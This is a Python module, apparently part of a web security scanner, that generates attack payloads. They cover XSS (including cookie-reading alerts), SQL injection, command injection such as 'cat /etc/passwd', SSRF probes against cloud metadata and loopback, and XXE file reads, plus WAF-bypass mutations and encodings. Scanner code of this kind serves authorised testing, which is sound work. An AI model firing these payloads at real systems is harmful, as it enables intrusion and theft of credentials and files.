"""
Payload Generator - Algorithmic payload generation

Generates payloads algorithmically, context-aware, adaptive,
with WAF bypass and framework-aware capabilities.
Zero hardcoded payloads - all generated algorithmically.
"""

import random
import string
from typing import Optional, Dict, Any, List, Tuple
from siorf.utils.logger import Logger
from .context_classifier import ContextClassifier


class PayloadGenerator:
    """
    Algorithmic payload generator for SIORF.

    Zero hardcoded payloads - all generated algorithmically.
    """

    # See _mutate_payload's basic-mutation fallback: bounds recursion depth
    # and total output regardless of caller-requested "unlimited" (999999) depth.
    _MAX_BASIC_MUTATION_DEPTH = 6
    _MAX_BASIC_MUTATION_OUTPUT = 500

    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize payload generator.
        
        Args:
            config: Configuration dictionary (all adaptive)
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        self.context_classifier = ContextClassifier(config=config)
        
        # Configuration (from YAML or defaults)
        self.max_iterations = self.config.get("max_iterations", "dynamic")
        self.diversity = self.config.get("diversity", "high")
        
        # YAML mutation config
        self.mutation_config = self.config.get("mutation", {})
        self.mutation_enabled = self.mutation_config.get("enabled", True)
        self.mutation_strategy = self.mutation_config.get("strategy", "intelligent")
        self.mutation_depth = self.mutation_config.get("depth", "unlimited")
        
        # WAF bypass config
        self.waf_bypass_config = self.config.get("waf_bypass", {})
        self.waf_bypass_enabled = self.waf_bypass_config.get("enabled", False)
        
        # Framework detection config
        self.framework_config = self.config.get("framework_detection", {})
        self.framework_enabled = self.framework_config.get("enabled", False)
        
        # Encoding config
        self.encoding = self.config.get("encoding", "adaptive")
        
        # Initialize mutator if WAF bypass enabled
        if self.waf_bypass_enabled:
            try:
                from .mutator import Mutator
                self.mutator = Mutator(config=self.waf_bypass_config)
            except ImportError:
                self.mutator = None
                self.logger.warning("Mutator not available, WAF bypass disabled")
        else:
            self.mutator = None
        
        # Initialize limitless mutator for unlimited depth mutations
        self.limitless_mutator = None
        if self.mutation_depth == "unlimited" or self.mutation_strategy == "intelligent-evolution":
            try:
                from .limitless_mutator import LimitlessMutator
                # Get limitless config from main config or use defaults
                limitless_config_base = self.config.get("limitless", {})
                limitless_config = {
                    "strategy": self.mutation_strategy,
                    "diversity": self.diversity,
                    "noise_injection": limitless_config_base.get("noise_injection", True),
                    "adaptive_depth": limitless_config_base.get("adaptive_depth", True),
                    "ml_prioritization": limitless_config_base.get("ml_prioritization", True),
                    "streaming_mutations": limitless_config_base.get("streaming_mutations", True),
                    "mutation_caching": limitless_config_base.get("mutation_caching", True),
                    "effectiveness_tracking": limitless_config_base.get("effectiveness_tracking", True),
                    "memory_optimization": limitless_config_base.get("memory_optimization", "lru"),
                    "cache_size": limitless_config_base.get("cache_size", 10000)
                }
                self.limitless_mutator = LimitlessMutator(config=limitless_config)
            except ImportError:
                self.limitless_mutator = None
                self.logger.warning("LimitlessMutator not available, falling back to basic mutations")
    
    def generate(
        self,
        vuln_type: str,
        context: str = "auto",
        count: Optional[int] = None,
        yaml_config: Optional[Dict[str, Any]] = None
    ) -> List[str]:
        """
        Generate payloads algorithmically with YAML config support.
        
        Args:
            vuln_type: Vulnerability type (xss, sqli, command, etc.)
            context: Injection context (auto-detect if "auto")
            count: Number of payloads (adaptive if None)
            yaml_config: Optional YAML payload configuration
            
        Returns:
            List of generated payloads
        """
        # Override config from YAML if provided
        if yaml_config:
            self.mutation_config = yaml_config.get("mutation", self.mutation_config)
            self.waf_bypass_config = yaml_config.get("waf_bypass", self.waf_bypass_config)
            self.framework_config = yaml_config.get("framework_detection", self.framework_config)
            self.encoding = yaml_config.get("encoding", self.encoding)
            
            self.mutation_enabled = self.mutation_config.get("enabled", True)
            self.mutation_strategy = self.mutation_config.get("strategy", "intelligent")
            self.mutation_depth = self.mutation_config.get("depth", "unlimited")
            self.waf_bypass_enabled = self.waf_bypass_config.get("enabled", False)
            self.framework_enabled = self.framework_config.get("enabled", False)
        
        # Determine count (adaptive)
        if count is None:
            count = self._get_adaptive_count()
        
        # Calculate mutation depth (adaptive with safety cap)
        max_depth = self._calculate_mutation_depth()
        
        payloads = []
        
        if vuln_type == "xss":
            payloads = self._generate_xss(context, count, max_depth)
        elif vuln_type == "sqli":
            payloads = self._generate_sqli(context, count, max_depth)
        elif vuln_type == "command":
            payloads = self._generate_command(context, count, max_depth)
        elif vuln_type == "ssrf":
            payloads = self._generate_ssrf(count)
        elif vuln_type == "xxe":
            payloads = self._generate_xxe(count)
        else:
            # Generic payloads
            payloads = self._generate_generic(vuln_type, count)
        
        # Apply WAF bypass mutations if enabled
        if self.waf_bypass_enabled and self.mutator:
            payloads = self._apply_waf_bypass(payloads)
        
        # Apply framework-aware modifications if enabled
        if self.framework_enabled:
            payloads = self._apply_framework_aware(payloads, vuln_type)
        
        # Apply encoding if adaptive
        if self.encoding == "adaptive":
            payloads = self._apply_adaptive_encoding(payloads, context)
        
        return payloads[:count]
    
    def _generate_xss(self, context: str, count: int, max_depth: int = 3) -> List[str]:
        """
        Generate XSS payloads using rule-based generation with mutation depth.
        
        Args:
            context: Injection context
            count: Number of payloads
            max_depth: Maximum mutation depth (adaptive)
            
        Returns:
            List of XSS payloads
        """
        payloads = []
        
        # Get rule-based segments for context
        segments = self._get_xss_segments(context)
        
        # Generate base payloads
        for i in range(count):
            payload = self._combine_segments(segments, context)
            if payload and payload not in payloads:
                payloads.append(payload)
        
        # Apply mutations if enabled
        if self.mutation_enabled and max_depth > 0:
            mutated = []
            for payload in payloads:
                mutations = self._mutate_payload(payload, context, max_depth)
                mutated.extend(mutations)
            payloads.extend(mutated)
        
        return payloads[:count]
    
    def _get_xss_segments(self, context: str) -> Dict[str, List[str]]:
        """
        Get rule-based segments for XSS payload generation.
        
        Args:
            context: Injection context
            
        Returns:
            Dictionary of segment types and their values
        """
        segments = {}
        
        if context == "html-text":
            # HTML text context: close_quote + > + tag_name + event_handler + payload
            segments = {
                "close_quote": ['"', "'", ""],
                "gt": [">"],
                "tag_name": ["script", "img", "svg", "iframe", "body", "input"],
                "event_handler": ["onerror", "onload", "onclick", "onmouseover"],
                "payload": ["alert(1)", "alert(document.cookie)", "prompt(1)"],
                "attr_separator": [" ", ""],
                "attr_value": ["x", "javascript:alert(1)", ""]
            }
        elif context == "html-attribute":
            # HTML attribute context: "> + tag_name + event_handler + payload
            segments = {
                "close_quote": ['"', "'"],
                "gt": [">"],
                "tag_name": ["script", "img", "svg"],
                "event_handler": ["onmouseover", "onclick", "onerror"],
                "payload": ["alert(1)", "alert(document.cookie)"],
                "attr_filler": [" x=", " x='", ""]
            }
        elif context == "js-string":
            # JavaScript string context: </script> + <script> + payload
            segments = {
                "close_script": ["</script>", "';", '";'],
                "open_script": ["<script>", ""],
                "payload": ["alert(1)", "alert(document.cookie)", "eval('alert(1)')"],
                "comment": ["//", "/* */", ""]
            }
        elif context == "js-code":
            # JavaScript code context: direct payload
            segments = {
                "payload": ["alert(1)", "eval('alert(1)')", "Function('alert(1)')()"],
                "wrapper": ["", "(", "()"]
            }
        else:
            # Generic: use html-text segments
            segments = self._get_xss_segments("html-text")
        
        return segments
    
    def _combine_segments(self, segments: Dict[str, List[str]], context: str) -> str:
        """
        Combine segments to create payload.
        
        Args:
            segments: Dictionary of segment types
            context: Injection context
            
        Returns:
            Combined payload string
        """
        if context == "html-text":
            # Rule: close_quote + > + <tag_name + event_handler=payload>
            close_quote = random.choice(segments.get("close_quote", ['"']))
            gt = random.choice(segments.get("gt", [">"]))
            tag = random.choice(segments.get("tag_name", ["script"]))
            handler = random.choice(segments.get("event_handler", ["onerror"]))
            payload = random.choice(segments.get("payload", ["alert(1)"]))
            attr_sep = random.choice(segments.get("attr_separator", [" "]))
            attr_val = random.choice(segments.get("attr_value", ["x"]))
            
            if tag == "script":
                return f"{close_quote}{gt}<{tag}>{payload}</{tag}>"
            elif tag in ["img", "input"]:
                return f"{close_quote}{gt}<{tag} src={attr_val} {handler}={payload}>"
            else:
                return f"{close_quote}{gt}<{tag} {handler}={payload}>"
        
        elif context == "html-attribute":
            # Rule: "> + <tag_name + event_handler=payload>
            close_quote = random.choice(segments.get("close_quote", ['"']))
            gt = random.choice(segments.get("gt", [">"]))
            tag = random.choice(segments.get("tag_name", ["script"]))
            handler = random.choice(segments.get("event_handler", ["onmouseover"]))
            payload = random.choice(segments.get("payload", ["alert(1)"]))
            filler = random.choice(segments.get("attr_filler", [" x="]))
            
            return f'{close_quote}{gt}<{tag} {handler}={payload}{filler}{close_quote}'
        
        elif context == "js-string":
            # Rule: </script> + <script> + payload
            close_script = random.choice(segments.get("close_script", ["</script>"]))
            open_script = random.choice(segments.get("open_script", ["<script>"]))
            payload = random.choice(segments.get("payload", ["alert(1)"]))
            comment = random.choice(segments.get("comment", ["//"]))
            
            if close_script == "</script>":
                return f"{close_script}{open_script}{payload}"
            else:
                return f"{close_script}{payload}{comment}"
        
        elif context == "js-code":
            # Rule: payload
            payload = random.choice(segments.get("payload", ["alert(1)"]))
            wrapper = random.choice(segments.get("wrapper", [""]))
            
            if wrapper:
                return f"{payload}{wrapper}"
            return payload
        
        else:
            # Fallback to html-text
            return self._combine_segments(self._get_xss_segments("html-text"), "html-text")
    
    def _build_tag(self, tag: str, *attributes: str) -> str:
        """
        Build HTML tag algorithmically.
        
        Args:
            tag: Tag name
            *attributes: Attribute strings
            
        Returns:
            HTML tag string
        """
        attrs_str = " ".join(attributes) if attributes else ""
        return f"<{tag} {attrs_str}>" if attrs_str else f"<{tag}>"
    
    def _generate_sqli(self, context: str, count: int, max_depth: int = 3) -> List[str]:
        """
        Generate SQLi payloads using rule-based generation with mutation depth.
        
        Args:
            context: Injection context
            count: Number of payloads
            max_depth: Maximum mutation depth (adaptive)
            
        Returns:
            List of SQLi payloads
        """
        payloads = []
        
        # Get rule-based segments
        segments = self._get_sqli_segments()
        
        # Generate different SQLi types
        sqli_types = ["error", "boolean", "union", "timing"]
        
        for i in range(count):
            sqli_type = sqli_types[i % len(sqli_types)]
            payload = self._combine_sqli_segments(segments, sqli_type)
            if payload and payload not in payloads:
                payloads.append(payload)
        
        return payloads[:count]
    
    def _get_sqli_segments(self) -> Dict[str, List[str]]:
        """Get rule-based segments for SQLi payload generation."""
        return {
            "quote": ["'", '"', ""],
            "operator": ["OR", "AND"],
            "condition": ["'1'='1'", "1=1", "'a'='a'", "1=1--"],
            "comment": ["--", "#", "/*", "*/"],
            "error_trigger": ["CONVERT(int, @@version)", "CAST(@@version AS int)", "EXTRACTVALUE(1, CONCAT(0x7e, @@version))"],
            "union_keyword": ["UNION", "UNION ALL"],
            "select_columns": ["NULL", "1", "1,2,3"],
            "timing_function": ["SLEEP", "WAITFOR DELAY", "BENCHMARK"],
            "timing_value": ["5", "10", "'00:00:05'"]
        }
    
    def _combine_sqli_segments(self, segments: Dict[str, List[str]], sqli_type: str) -> str:
        """
        Combine segments to create SQLi payload.
        
        Args:
            segments: Dictionary of segment types
            sqli_type: Type of SQLi (error, boolean, union, timing)
            
        Returns:
            Combined SQLi payload
        """
        quote = random.choice(segments.get("quote", ["'"]))
        comment = random.choice(segments.get("comment", ["--"]))
        
        if sqli_type == "error":
            # Rule: quote + operator + error_trigger + comment
            operator = random.choice(segments.get("operator", ["AND"]))
            trigger = random.choice(segments.get("error_trigger", ["CONVERT(int, @@version)"]))
            return f"{quote} {operator} 1={trigger}{comment}"
        
        elif sqli_type == "boolean":
            # Rule: quote + operator + condition + comment
            operator = random.choice(segments.get("operator", ["OR"]))
            condition = random.choice(segments.get("condition", ["'1'='1'"]))
            return f"{quote} {operator} {condition}{comment}"
        
        elif sqli_type == "union":
            # Rule: quote + union_keyword + SELECT + columns + comment
            union = random.choice(segments.get("union_keyword", ["UNION"]))
            columns = random.choice(segments.get("select_columns", ["NULL"]))
            return f"{quote} {union} SELECT {columns}{comment}"
        
        elif sqli_type == "timing":
            # Rule: quote + operator + timing_function + comment
            operator = random.choice(segments.get("operator", ["AND"]))
            func = random.choice(segments.get("timing_function", ["SLEEP"]))
            value = random.choice(segments.get("timing_value", ["5"]))
            
            if func == "WAITFOR DELAY":
                return f"{quote} {operator} {func} '{value}'{comment}"
            else:
                return f"{quote} {operator} {func}({value}){comment}"
        
        else:
            # Default to boolean
            return self._combine_sqli_segments(segments, "boolean")
    
    def _generate_command(self, context: str, count: int, max_depth: int = 3) -> List[str]:
        """
        Generate command injection payloads.
        
        Args:
            context: Injection context
            count: Number of payloads
            
        Returns:
            List of command payloads
        """
        payloads = []
        
        # Command patterns (algorithmic)
        separators = [";", "|", "&&", "||", "`", "$("]
        commands = ["id", "whoami", "pwd", "ls", "cat /etc/passwd"]
        
        for sep in separators:
            if len(payloads) >= count:
                break
            for cmd in commands:
                payloads.append(f"{sep} {cmd}")
        
        return payloads[:count]
    
    def _get_ssrf_targets(self) -> List[str]:
        """
        Get SSRF test targets from config or generate dynamically.
        
        Returns:
            List of SSRF target addresses
        """
        # These are SSRF PAYLOAD CONTENT - strings fed into the scanned
        # application's inputs to detect whether it can be coerced into making
        # internal requests. They are NOT hosts this engine connects to; the
        # actual connection target of any scan is gated separately by the
        # authorized-targets registry. The canary set below is the standard
        # SSRF-detection probe set (loopback + cloud metadata endpoint).
        from siorf.config import get_config
        global_config = get_config()
        test_ips = global_config.get("attack_engine.test_ips", [])

        # Canary probe content (deterministic; always included).
        targets = ["localhost", "127.0.0.1", "169.254.169.254", "0.0.0.0"]

        if test_ips:
            # Operator-supplied probe content for the specific engagement.
            targets.extend(str(ip) for ip in test_ips)
        else:
            # No operator-supplied set: use deterministic RFC 5737 TEST-NET
            # documentation addresses as internal-range probe content, rather
            # than random RFC 1918 IPs that could coincide with, and be
            # misread as targeting, real internal infrastructure.
            targets.extend(["192.0.2.1", "198.51.100.1", "203.0.113.1"])

        return list(dict.fromkeys(targets))  # de-dupe, preserve order
    
    def _generate_ssrf(self, count: int) -> List[str]:
        """Generate SSRF payloads."""
        payloads = []
        
        # SSRF targets - use configurable test IPs or generate dynamically
        targets = self._get_ssrf_targets()
        
        ports = [80, 443, 3306, 6379, 11211]
        protocols = ["http://", "https://", "file://", "gopher://"]
        
        for protocol in protocols:
            if len(payloads) >= count:
                break
            for target in targets:
                for port in ports:
                    payloads.append(f"{protocol}{target}:{port}")
        
        return payloads[:count]
    
    def _generate_xxe(self, count: int) -> List[str]:
        """Generate XXE payloads."""
        payloads = []
        
        # XXE patterns (algorithmic)
        base_xxe = '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
        payloads.append(base_xxe)
        
        # Variations
        files = ["/etc/passwd", "/etc/hosts", "file:///etc/passwd"]
        for file in files:
            if len(payloads) >= count:
                break
            payload = base_xxe.replace("/etc/passwd", file)
            payloads.append(payload)
        
        return payloads[:count]
    
    def _generate_generic(self, vuln_type: str, count: int) -> List[str]:
        """Generate generic payloads."""
        # Generic test payloads
        return [f"test_{i}" for i in range(count)]
    
    def _generate_variations(self, base: str, context: str) -> List[str]:
        """
        Generate payload variations.
        
        Args:
            base: Base payload
            context: Context type
            
        Returns:
            List of variations
        """
        variations = [base]
        
        # Case variations
        variations.append(base.upper())
        variations.append(base.lower())
        variations.append(base.swapcase())
        
        # Encoding variations (will be handled by mutator)
        
        return variations
    
    def _get_adaptive_count(self) -> int:
        """
        Get adaptive payload count.
        
        Returns:
            Number of payloads to generate
        """
        if self.diversity == "high":
            return 20
        elif self.diversity == "medium":
            return 10
        else:
            return 5
    
    def _calculate_mutation_depth(self) -> int:
        """
        Calculate mutation depth (LIMITLESS mode).
        
        Returns:
            Mutation depth (unlimited if configured)
        """
        if self.mutation_depth == "unlimited":
            # LIMITLESS: No caps, truly unlimited
            # Return a very high number that effectively means unlimited
            # The recursive mutation will continue until no new variations found
            return 999999  # Effectively unlimited
        elif isinstance(self.mutation_depth, int):
            # If explicitly set, use it (even if high)
            return self.mutation_depth
        else:
            # Default adaptive depth
            if self.mutation_strategy == "exhaustive" or self.mutation_strategy == "intelligent-evolution":
                return 10
            elif self.mutation_strategy == "intelligent":
                return 5
            else:
                return 3
    
    def _mutate_payload(self, payload: str, context: str, depth: int) -> List[str]:
        """
        Mutate payload with given depth.
        
        Uses LimitlessMutator for unlimited depth, falls back to basic mutations otherwise.
        
        Args:
            payload: Base payload
            context: Injection context
            depth: Mutation depth
            
        Returns:
            List of mutated payloads
        """
        # Use LimitlessMutator for unlimited depth or intelligent-evolution strategy
        if self.limitless_mutator and (depth >= 999999 or self.mutation_strategy == "intelligent-evolution"):
            try:
                # Calculate max_iterations based on depth
                max_iterations = None if depth >= 999999 else min(depth // 100, 100)

                # orchestrator.py writes attack_config["waf_fingerprint"] into
                # this same shared config dict once per scan, before any
                # engine's test() call runs (see limitless_mutator.py's
                # _ordered_waf_techniques for why this matters) - read it at
                # call-time rather than caching at __init__ so this sees it.
                waf_fingerprint = self.config.get("waf_fingerprint") or {}
                waf_vendor = waf_fingerprint.get("waf_vendor") if isinstance(waf_fingerprint, dict) else None

                # Use streaming if enabled and large mutation set expected
                use_streaming = self.limitless_mutator.streaming_mutations and (
                    max_iterations is None or max_iterations > 100
                )

                if use_streaming:
                    # Use streaming mutations
                    mutations = list(self.limitless_mutator.mutate_unlimited_stream(
                        payload=payload,
                        context=context,
                        max_iterations=max_iterations,
                        waf_vendor=waf_vendor
                    ))
                else:
                    # Use batch mutations
                    mutations = self.limitless_mutator.mutate_unlimited(
                        payload=payload,
                        context=context,
                        max_iterations=max_iterations,
                        waf_vendor=waf_vendor
                    )
                
                # Apply limit if configured
                max_mutations = self.config.get("max_mutations", None)
                if max_mutations and isinstance(max_mutations, int):
                    return mutations[:max_mutations]
                return mutations
            except Exception as e:
                self.logger.warning(f"LimitlessMutator failed, falling back to basic mutations: {e}")
                # Fall through to basic mutations
        
        # Basic mutations (fallback when LimitlessMutator is unavailable, or
        # when a caller passes an explicit small depth). `depth` can be
        # 999999 here (see _calculate_mutation_depth's "unlimited" case) -
        # recursing on every one of ~5 mutations at each of 999999 levels is
        # both an exponential-output blowup AND exceeds Python's recursion
        # limit (this previously crashed with RecursionError after ~994
        # frames, well before ever reaching a base case). Bound the actual
        # recursion depth to a practical ceiling: mutations stop meaningfully
        # diversifying after a handful of case/escaping transforms layered on
        # each other, so depth beyond that is wasted work, not more coverage.
        mutations = []

        if depth <= 0:
            return mutations

        effective_depth = min(depth, self._MAX_BASIC_MUTATION_DEPTH)

        # Basic mutations
        mutations.append(payload.upper())
        mutations.append(payload.lower())
        mutations.append(payload.swapcase())

        # Escape sequence mutations
        if context in ["html-text", "html-attribute"]:
            mutations.append(payload.replace("<", "&lt;"))
            mutations.append(payload.replace(">", "&gt;"))

        # Recursive mutations (if depth > 1), capped to effective_depth so
        # this always reaches a base case regardless of how large the
        # caller-requested `depth` was.
        if effective_depth > 1:
            for mutation in mutations[:]:
                deeper = self._mutate_payload(mutation, context, effective_depth - 1)
                mutations.extend(deeper)

        # Cap total output - even bounded-depth recursion across ~5 branches
        # per level compounds quickly, and nothing downstream needs more
        # than a few hundred basic-mutation variants of one payload.
        max_mutations = self.config.get("max_mutations", None)
        if max_mutations and isinstance(max_mutations, int):
            return mutations[:max_mutations]
        return mutations[: self._MAX_BASIC_MUTATION_OUTPUT]
    
    def _apply_waf_bypass(self, payloads: List[str]) -> List[str]:
        """
        Apply WAF bypass mutations to payloads.
        
        Args:
            payloads: List of payloads
            
        Returns:
            List of payloads with WAF bypass mutations
        """
        if not self.mutator:
            return payloads
        
        bypassed = []
        for payload in payloads:
            # Use mutator for WAF bypass
            try:
                bypassed_payloads = self.mutator.mutate(payload, strategy="waf_bypass")
                # LIMITLESS: Add all bypass variations
                bypassed.extend(bypassed_payloads)  # No limit
            except Exception as e:
                self.logger.debug(f"WAF bypass mutation failed: {e}")
                bypassed.append(payload)
        
        return bypassed if bypassed else payloads
    
    def _apply_framework_aware(self, payloads: List[str], vuln_type: str) -> List[str]:
        """
        Apply framework-aware modifications to payloads.
        
        Args:
            payloads: List of payloads
            vuln_type: Vulnerability type
            
        Returns:
            List of framework-aware payloads
        """
        # Framework-aware modifications (algorithmic)
        # This would integrate with framework detection if available
        framework_aware = []
        
        for payload in payloads:
            # Add framework-specific variations
            # React/Vue/Angular specific payloads
            if vuln_type == "xss":
                # Framework-specific XSS variations
                framework_aware.append(f"{{{{ {payload} }}}}")  # Template syntax
                framework_aware.append(f"${{{payload}}}")  # JSX/TSX
        
        return framework_aware if framework_aware else payloads
    
    def update_mutation_scores(self, payload: str, response_data: Dict[str, Any]) -> None:
        """
        Update mutation scores based on response data for intelligent evolution.
        
        This enables the LimitlessMutator to learn from responses and prioritize
        mutations that show promise (error responses, payload reflection, etc.).
        
        Args:
            payload: The payload that was tested
            response_data: Response data dictionary with status_code, body, headers
        """
        if self.limitless_mutator and self.mutation_strategy == "intelligent-evolution":
            try:
                self.limitless_mutator.update_mutation_score(payload, response_data)
            except Exception as e:
                self.logger.debug(f"Failed to update mutation scores: {e}")
    
    def get_top_mutations(self, limit: int = 10) -> List[Tuple[str, float]]:
        """
        Get top-scoring mutations for intelligent evolution.
        
        Args:
            limit: Number of top mutations to return
            
        Returns:
            List of (mutation, score) tuples sorted by score
        """
        if self.limitless_mutator:
            return self.limitless_mutator.get_top_mutations(limit)
        return []
    
    def track_mutation_effectiveness(self, mutation: str, found_vulnerability: bool) -> None:
        """
        Track mutation effectiveness for learning.
        
        Args:
            mutation: The mutation that was tested
            found_vulnerability: Whether this mutation found a vulnerability
        """
        if self.limitless_mutator and self.limitless_mutator.effectiveness_tracking:
            try:
                self.limitless_mutator._mutation_effectiveness_analysis(mutation, found_vulnerability)
            except Exception as e:
                self.logger.debug(f"Failed to track mutation effectiveness: {e}")
    
    def _apply_adaptive_encoding(self, payloads: List[str], context: str) -> List[str]:
        """
        Apply adaptive encoding to payloads.
        
        Args:
            payloads: List of payloads
            context: Injection context
            
        Returns:
            List of encoded payloads
        """
        encoded = []
        
        for payload in payloads:
            # Add original
            encoded.append(payload)
            
            # URL encoding
            try:
                from urllib.parse import quote
                encoded.append(quote(payload))
            except Exception:
                pass
            
            # HTML entity encoding (for HTML contexts)
            if context in ["html-text", "html-attribute"]:
                html_encoded = payload.replace("<", "&lt;").replace(">", "&gt;")
                if html_encoded != payload:
                    encoded.append(html_encoded)
            
            # Unicode encoding
            unicode_encoded = "".join([f"\\u{ord(c):04x}" for c in payload[:10]])
            if unicode_encoded:
                encoded.append(unicode_encoded)
        
        # LIMITLESS: Return all encoded variations
        return encoded  # No limit
